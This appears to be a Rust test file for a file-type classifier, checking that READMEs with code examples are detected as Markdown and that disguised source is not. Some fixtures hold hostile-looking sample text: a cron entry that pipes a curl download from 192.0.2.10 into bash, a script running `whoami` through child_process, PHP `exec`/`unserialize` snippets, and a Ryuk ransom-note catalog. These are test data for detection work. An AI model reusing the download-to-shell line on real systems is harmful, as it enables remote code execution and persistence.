use super::*;
use crate::{FileId, FileType};
use std::path::Path;

#[test]
fn fences_indented_under_list_items_count() {
    let doc = b"## Workbench with wolfSSL\n\
1. Include the following at the top of usrAppInit.c:\n\n\
```c\n\
#include <wolfssl/ssl.h>\n\
extern int benchmark_test(void* args);\n\
```\n\n\
2. Call it from `usrAppInit()`:\n\n\
```c\n\
typedef struct func_args { int argc; char** argv; } func_args;\n\
func_args args;\n\
wolfcrypt_test(&args);\n\
```\n";
    assert!(document_structure(doc));
    let id = FileId::from_path_and_bytes(Path::new("README.md"), doc);
    assert_eq!(id.file_type(), FileType::Markdown);
}

/// Prose that says "package" twice before the first fence is not a Kotlin
/// `package` header; the README stays Markdown.
#[test]
fn prose_package_mentions_do_not_score_as_kotlin() {
    let doc = b"# config-normalizer\n\n\
A service installs the package inside a freshly built CI image.\n\n\
Nothing. No package name, no version, no file paths.\n\n\
```js\n\
const normalize = require('config-normalizer');\n\
```\n";
    assert!(document_structure(doc));
    let id = FileId::from_path_and_bytes(Path::new("README.md"), doc);
    assert_eq!(id.file_type(), FileType::Markdown);
}

#[test]
fn readmes_with_program_examples_remain_markdown() {
    for bytes in [
        include_bytes!("../../../testdata/markdown/puppeteer-browsers-readme.md").as_slice(),
        include_bytes!("../../../testdata/markdown/https-proxy-agent-readme.md").as_slice(),
        include_bytes!("../../../testdata/markdown/debug-readme.md").as_slice(),
        include_bytes!("../../../testdata/markdown/proxy-agent-readme.md").as_slice(),
        include_bytes!("../../../testdata/markdown/appsec-front-matter-policy.md").as_slice(),
    ] {
        let id = FileId::from_path_and_bytes(Path::new("README.md"), bytes);
        assert_eq!(id.file_type(), FileType::Markdown);
        assert!(!id.extension_mismatch());
    }
}

#[test]
fn prose_sections_with_indented_examples_are_markdown() {
    let doc = b"# Bot analysis\n\nCode for the botnet appears here.\n\nThis bot has two parts in total:\n\n1. A constantly executing TCP server.\n2. A program executed every ten minutes.\n\nThe controller can change which addresses use the relay.\nPermission by address can be given or revoked.\nIt looks like access to relays was sold.\n\n## Analysis\n\n    exec($command);\n";
    let id = FileId::from_path_and_bytes(Path::new("README.md"), doc);
    assert_eq!(id.file_type(), FileType::Markdown);
    assert!(!id.extension_mismatch());

    let code = b"# Script description\nimport os\nimport sys\ndef run():\n    return os.getcwd()\n# Another heading\nprint(run())\n";
    assert_eq!(
        FileId::from_path_and_bytes(Path::new("notes.md"), code).file_type(),
        FileType::Python
    );
    let docstring = b"# Guide\n\"\"\"\nThis script has several descriptive words.\nAnother line of ordinary description appears here.\nA third line has enough words too.\n# Another heading\n\"\"\"\nimport os\nimport sys\nprint(os.getcwd())\n";
    assert_eq!(
        FileId::from_path_and_bytes(Path::new("notes.md"), docstring).file_type(),
        FileType::Python
    );
}

#[test]
fn inline_code_in_prose_does_not_turn_document_into_source() {
    let doc = b"# Runner\n\n`runner.c` is the daemon implementation.\n\nThe server waits on a pipe for requests.\nIt loads the received program in a child.\nThe parent continues to wait for requests.\n\nUse `memexec($_GET['url'], $_GET['args'])` in a web page.\n\n## TODO\nMore documentation follows here.\n";
    assert_eq!(
        FileId::from_path_and_bytes(Path::new("README.md"), doc).file_type(),
        FileType::Markdown
    );
    let source = b"# Runner\nimport os\nimport sys\nprint('ordinary text with several words here')\nprint('another descriptive line with many words')\nprint('one more descriptive line with several words')\n# TODO\nexec('print(1)')\n";
    assert_eq!(
        FileId::from_path_and_bytes(Path::new("notes.md"), source).file_type(),
        FileType::Python
    );
}

#[test]
fn tutorial_without_title_with_fenced_examples_is_markdown() {
    let doc = b"The console can run commands when a session is opened.\n\n```bash\nreaction set\n```\n\nThe following example connects a client to the server.\n\n```python\nimport asyncio\nasyncio.run(main())\n```\n";
    assert_eq!(
        FileId::from_path_and_bytes(Path::new("tutorial.md"), doc).file_type(),
        FileType::Markdown
    );
    let source = b"import os # this source file has a long explanatory comment here\n\n```python\nexample\n```\n\nAnother example is shown in the next block.\n\n```python\nexample\n```\n";
    assert!(!document_structure(source));
}

#[test]
fn labeled_fenced_catalog_is_markdown() {
    let doc = b"Extension(s):\n```\n.RYK\n```\nRansom Note(s):\n```\nRyukReadMe.txt\n```\n```\nYour files are encrypted.\n```\n";
    assert_eq!(
        FileId::from_path_and_bytes(Path::new("README.md"), doc).file_type(),
        FileType::Markdown
    );
    for code in [
        b"#!/bin/sh\necho test\n```\nx\n```\n```\ny\n```\n".as_slice(),
        b"Label:\nprint('payload')\n```\nx\n```\n```\ny\n```\n",
        b"Label:\n```\nx\n```\nSome prose\n```\ny\n```\n",
    ] {
        assert!(!document_structure(code));
    }
}

#[test]
fn fenced_document_shapes() {
    for bytes in [
        b"# Guide\n\n```js\nconst x = require('fs');\n```\n".as_slice(),
        b"Title\n=====\n\n~~~python\nimport os\n~~~\n",
        b"\xef\xbb\xbf\r\n## Guide\r\n   ````js\r\n```\r\n   `````\r\n",
    ] {
        assert!(document_structure(bytes));
    }
    for bytes in [
        b"const x = require('fs');\n```\nx\n```\n".as_slice(),
        b"# Guide\n```js\nx\n~~~\n",
        b"# Guide\n````js\nx\n```\n",
        b"# Guide\n```js\nx\n``` trailing\n",
        b"# Guide\n    ```js\nx\n    ```\n",
        b"# Guide\n```js`bad\nx\n```\n",
    ] {
        assert!(!document_structure(bytes));
    }
}

#[test]
fn front_matter_precedes_fenced_document_not_disguised_source() {
    let doc = b"---\ninclusion: always\npriority: 0\napplies_to:\n  - all_languages\n---\n\n# Security policy\n\nDo not generate insecure code.\n\n```javascript\nconst x = require('fs');\n```\n";
    assert!(document_structure(doc));
    let id = FileId::from_path_and_bytes(Path::new("appsec-rules.md"), doc);
    assert_eq!(id.file_type(), FileType::Markdown);
    assert!(!id.extension_mismatch());
    for bytes in [
        b"---\ninclusion: always\n# Guide\n```js\nx\n```\n".as_slice(),
        b"---\nconst x = require('fs');\n---\n# Guide\n```js\nx\n```\n",
        b"---\ntitle: Guide\n---\nconst x = require('fs');\n```js\nx\n```\n",
        b"---\ntitle: Guide\n---\n# Guide\nconst x = require('fs');\n```js\nx\n```\n",
    ] {
        assert!(!document_structure(bytes));
    }
}

#[test]
fn source_and_magic_still_override_markdown_names() {
    for (bytes, expected) in [
        (b"const fs = require('fs');\nmodule.exports = function () { return fs.readFileSync('x'); };\n".as_slice(), FileType::JavaScript),
        (b"#!/bin/sh\n# Guide\n```\nx\n```\n", FileType::Shell),
        (b"# Guide\nimport os\nimport sys\ndef run():\n    return os.getcwd()\ntext = '''\n```\nexample\n```\n'''\n", FileType::Python),
        (b"\x7fELF\x02\x01\x01\0# Guide\n```\nx\n```\n", FileType::Elf),
    ] {
        assert_eq!(FileId::from_path_and_bytes(Path::new("notes.md"), bytes).file_type(), expected);
    }
}

#[test]
fn document_probe_is_bounded_and_handles_all_truncations() {
    let mut bytes = b"# Guide\n```js\n".to_vec();
    bytes.resize(WINDOW - 2, b'x');
    bytes.extend_from_slice(b"\n```\n");
    assert!(!document_structure(&bytes));
    let sample = include_bytes!("../../../testdata/markdown/https-proxy-agent-readme.md");
    for end in 0..=sample.len() {
        let _ = document_structure(&sample[..end]);
    }
}

#[test]
fn spdx_comment_header_before_heading_is_markdown() {
    let doc = b"<!-- SPDX-License-Identifier: CC-BY-SA-4.0 -->\n<!-- SPDX-FileCopyrightText: Example -->\n\n# Deserialization Prevention\n\n## Attack Vectors\n\n```php\n<?php\n$obj = unserialize($payload);\n```\n";
    assert!(document_structure(doc));
    let id = FileId::from_path_and_bytes(Path::new("deserialization-prevention.md"), doc);
    assert_eq!(id.file_type(), FileType::Markdown);
    // A comment line alone does not make source a document.
    assert!(!document_structure(b"<!-- x -->\n<?php\necho 1;\n"));
}

/// GitHub READMEs often open with an HTML title instead of `#`.
#[test]
fn html_title_precedes_fenced_document() {
    let doc =
        b"<h1 align=\"center\"><img src=\"https://example.com/logo.svg\" alt=\"kv\"></h1>\n\n\
> Simple key-value storage with support for multiple backends\n\n\
## Usage\n\n\
```js\n\
const Keyv = require('keyv');\n\
const keyv = new Keyv();\n\
await keyv.set('foo', 'expires in 1 second', 1000);\n\
```\n";
    assert!(document_structure(doc));
    let id = FileId::from_path_and_bytes(Path::new("README.md"), doc);
    assert_eq!(id.file_type(), FileType::Markdown);
}

#[test]
fn leading_badge_precedes_fenced_document() {
    let doc = b"[![Component](./assets/logo.png)](https://example.com)\n\n\
React component for the specification, also available as a Web Component.\n\n\
## Installation\n\n\
```bash\n\
npm install example-component\n\
```\n\n\
Then import the component and render it in your application.\n\n\
```js\n\
import Component from \"example-component\";\n\
ReactDOM.render(<Component />, document.getElementById(\"root\"));\n\
```\n";
    assert!(document_structure(doc));
    let id = FileId::from_path_and_bytes(Path::new("README.md"), doc);
    assert_eq!(id.file_type(), FileType::Markdown);
}

#[test]
fn reference_badges_precede_fenced_document() {
    let doc = b"[![Build][ci-image]][ci-url]\n\
<br>\n\
[![npm][npm-image]][npm-url]\n\n\
[ci-image]: https://example.com/ci.svg\n\
[ci-url]: https://example.com/ci\n\
[npm-image]: https://example.com/npm.svg\n\
[npm-url]: https://example.com/npm\n\n\
# Example JavaScript API\n\n\
```\n\
$ npm install --save @example/web3.js\n\
```\n\n\
```js\n\
const web3 = require('@example/web3.js');\n\
```\n";
    assert!(document_structure(doc));
    let id = FileId::from_path_and_bytes(Path::new("README.md"), doc);
    assert_eq!(id.file_type(), FileType::Markdown);
}

/// Older READMEs indent their examples and have a single heading or none.
#[test]
fn indented_example_readmes_are_not_javascript() {
    let code = "\n\n    var abbrev = require(\"abbrev\");\n    var out = abbrev(\"foo\", \"fool\");\n    console.log(out);\n    module.exports = function (x) { return x; };\n";
    for opening in [
        "# abbrev-js\n\nUsage:",
        "node-asn1 is a library for ASN.1 data.",
    ] {
        let doc = format!("{opening}{code}");
        let id = FileId::from_path_and_bytes(Path::new("README.md"), doc.as_bytes());
        assert_eq!(id.file_type(), FileType::Markdown, "{opening}");
    }
    // A script renamed `.md` opens with code and keeps its language.
    let script = "var cp = require(\"child_process\");\ncp.exec(\"whoami\", function (e, o) { console.log(o); });\nmodule.exports = cp;\n";
    assert!(!opens_as_prose(script.as_bytes()));
    for opening in [
        "const x = 1;",
        "await main();",
        "key in map",
        "// build step",
        "#!/usr/bin/env node",
    ] {
        assert!(!opens_as_prose(opening.as_bytes()), "{opening}");
    }
}

/// Sponsor banners open some READMEs with a lower heading level.
#[test]
fn sponsor_banner_readme_is_not_javascript() {
    let code = "\n\n```js\nconst axios = require('axios');\naxios.get('/user').then(function (r) { console.log(r); });\nmodule.exports = axios;\n```\n";
    let doc = format!("<h3 align=\"center\">\n   Platinum sponsors\n</h3>{code}");
    assert!(opens_as_prose(doc.as_bytes()));
    let id = FileId::from_path_and_bytes(Path::new("README.md"), doc.as_bytes());
    assert_eq!(id.file_type(), FileType::Markdown);
}

/// A linked logo written as an HTML image is a badge line too.
#[test]
fn linked_html_logo_is_a_preamble_line() {
    let doc = "[<img src=\"logo.svg\" alt=\"keyv\">](https://example.com)\n\n# cache-manager\n";
    assert!(opens_as_prose(doc.as_bytes()));
    assert!(opens_as_prose(b"> High performance caching\n"));
}

#[test]
fn inline_code_in_the_introduction_is_not_source_evidence() {
    let doc = b"argparse\n========\n\nCLI arguments parser for node.js.\n\n\
- Pass options instead: `new ArgumentParser({ description: 'example', add_help: true })`.\n\
- Use string names: `.add_argument('-b', { type: 'int', help: 'help' })`.\n\n\
## Install\n\n```sh\nnpm install argparse\n```\n";
    assert!(document_structure(doc));
}

/// Eigen's benchmark `README` has no extension and a plain-words title.
#[test]
fn bare_readme_that_opens_as_prose_is_not_javascript() {
    let doc = b"Bench Template Library\n\n****\nIntroduction :\n\n\
function names, templates and `new` instances are compared.\n\n  $ mkdir build\n  $ cd build\n";
    let id = FileId::from_path_and_bytes(Path::new("README"), doc);
    assert_ne!(id.file_type(), FileType::JavaScript);
}

#[test]
fn html_logo_block_precedes_untitled_prose_with_fences() {
    let doc = b"<p align=\"center\">\n<a href=\"https://example.com\"><img src=\"logo.png\"></a>\n</p>\n\n\
thing is an easy-to-use Python wrapper for the Thing library.\n\n## Sample code\n\n\
```python\nimport thing\n```\n\nSave the result to a file:\n\n```python\nthing.save()\n```\n";
    let id = FileId::from_path_and_bytes(Path::new("README.md"), doc);
    assert_eq!(id.file_type(), FileType::Markdown);
}

#[test]
fn readme_openings_that_are_not_javascript() {
    for opening in [
        "<img align=\"right\" width=\"160\" src=\"https://example.com/logo.png\">",
        "[RFC6265](https://tools.ietf.org/html/rfc6265) Cookies for Node.js",
        "The [UNIX command](http://en.wikipedia.org/wiki/Rm_(Unix)) `rm -rf` for node.",
        "`jju` - a set of utilities to work with JSON documents",
        "<!--\n  -- This file is auto-generated.\n  -->\n\n# uuid",
        "<br/>\n\n<p align=\"center\">",
        "[Back to the main page](../../README.md)",
        "<a href=\"https://marked.js.org\">",
    ] {
        assert!(opens_as_prose(opening.as_bytes()), "{opening}");
    }
    for source in [
        "const doc = '[x](http://example.com)';",
        "x = `[x](http://example.com)`;",
        "// see [x](http://example.com)",
        "<!--\nvar a = 1;\n-->\nrequire('fs');",
        "`template`.length;",
    ] {
        assert!(!opens_as_prose(source.as_bytes()), "{source}");
    }
}

#[test]
fn mdx_page_with_front_matter_is_not_javascript() {
    let doc = b"---\ntitle: Spawn\ndescription: Spawn child processes\n---\n\n\
Spawn a child process and wait for it to finish before reading output.\n\n\
```ts\nconst proc = Bun.spawn([\"bun\", \"--version\"]);\n```\n\n\
You can also run the process synchronously when needed.\n\n\
```ts\nconst done = Bun.spawnSync([\"ls\"]);\n```\n";
    let id = FileId::from_path_and_bytes(Path::new("child-process.mdx"), doc);
    assert_eq!(id.file_type(), FileType::Markdown);
}

#[test]
fn emphasized_prose_with_inline_commands_is_markdown() {
    let doc = b"# Incident triage\n\n\
The examples summarize findings from a completed investigation.\n\n\
## Historical incident\n\n\
**Scenario**: Review a Linux server with an unusual cron entry.\n\n\
**Finding**: The cron file contains a download piped to the shell.\n\n\
- Contents: `* * * * * root curl -s http://192.0.2.10/example | bash`\n\n\
## Active incident\n\n\
**Scenario**: Review an unexpected process and its network activity.\n";
    let id = FileId::from_path_and_bytes(Path::new("examples.md"), doc);
    assert_eq!(id.file_type(), FileType::Markdown);
    assert!(!id.extension_mismatch());
}
